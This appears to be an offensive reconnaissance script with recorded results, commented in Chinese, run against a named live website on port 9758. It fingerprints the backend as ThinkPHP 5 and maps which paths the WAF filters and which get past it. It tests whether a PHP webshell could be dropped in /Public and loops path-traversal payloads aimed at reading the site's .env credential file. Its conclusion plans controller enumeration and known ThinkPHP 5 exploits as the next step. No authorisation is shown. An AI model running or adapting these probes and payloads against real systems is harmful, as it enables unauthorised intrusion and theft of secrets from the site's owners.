# yijingji 系 9758 静态面边界 + 单数 /Api 裸达 ThinkPHP 5 异常页
# 实测：2026-11-03 13:15–13:25 UTC，ARTEX 执行机 curl 直连 https://www.yijingji.club:9758
# 前置：无需 Cookie；目标走 CDN；页面级请求不触发 466，只有 /Apis 复数与 .git/.env/.bak 等关键词才被 WAF 拦

T=https://www.yijingji.club:9758

# ---------- 1) /Public 是真实物理静态目录（非 SPA 兜底） ----------
curl -sk -o /dev/null -w 'jquery.min.js  -> %{http_code} %{size_download} %{content_type}\n' \
  "$T/Public/js/jquery.min.js"
# HTTP/2 200  content-type: application/javascript  content-length: 96000

curl -sk -o /dev/null -w 'common.js      -> %{http_code} %{size_download}\n' \
  "$T/Public/common.js"
# 200 8612

# ---------- 2) 目录列举被 301 关到外部主机（本机不可列目录） ----------
curl -sk -D- -o /dev/null "$T/Public/js" | sed -n '1,12p'
# HTTP/2 301
# location: http://pc.1jingji.com/Public/js/     <-- 泄露兄弟主机，收作资产线索

# ---------- 3) /Public 下 PHP 不被解析（无法在该目录落 PHP 马） ----------
curl -sk -o /dev/null -w 'Public/1.php   -> %{http_code} %{size_download}\n' "$T/Public/1.php"
# 404 146   （146B 为 nginx 原生 404 页，不是业务 404）

# ---------- 4) 目录遍历全变体阴性（nginx 已规范化路径） ----------
for p in \
  "/Public/js/..%2f..%2f.env" \
  "/Public/..%2f..%2f.env" \
  "/Public/%2e%2e/%2e%2e/.env" \
  "/Public/....//....//.env" ; do
  printf '%-36s -> ' "$p"
  curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "$T$p"
done
# 一致返回 403 (146B nginx) 或 400，body 不含任何文件内容 => 遍历不可用，别再花包

# ---------- 5) 单数 /Api 绕过静态白名单，直抵 PHP-FPM，确认 ThinkPHP 5 ----------
curl -sk -D- "$T/Api/Index/getCountryPrefix"
# HTTP/2 404
# content-type: text/html; charset=UTF-8
# 936B body:
#   <title>系统发生错误</title>
#   ... <h1>非法操作:index</h1>
# => 状态码是 404，但这是 TP5 自己的异常页，说明 PHP 层真实可达、后端为 ThinkPHP 5
#    对照：复数前缀 /Apis/... 与 .git/.env/.bak 关键词被前置 466 WAF 精确拒绝

# ---------- 判据汇总 ----------
# 146B + text/html(nginx)  => nginx 层拒绝/未找到（PHP 未参与）
# text/html; charset=UTF-8 + TP5 异常页 => 已到达 PHP-FPM
# 200 + application/javascript + 真实大体积 => 磁盘上的静态文件
# 200 + 固定小体积 HTML => SPA 兜底，不代表路径存在

# ---------- 结论 ----------
# 该组合不可直接取 shell（/Public 不解析 PHP、遍历阴性），定级 low，作为攻击面边界结论记录。
# 有价值的产出：确认后端 = ThinkPHP 5 且 /Api 单数前缀可达 → 下一步转 /Api 控制器/方法枚举与 TP5 已知利用面。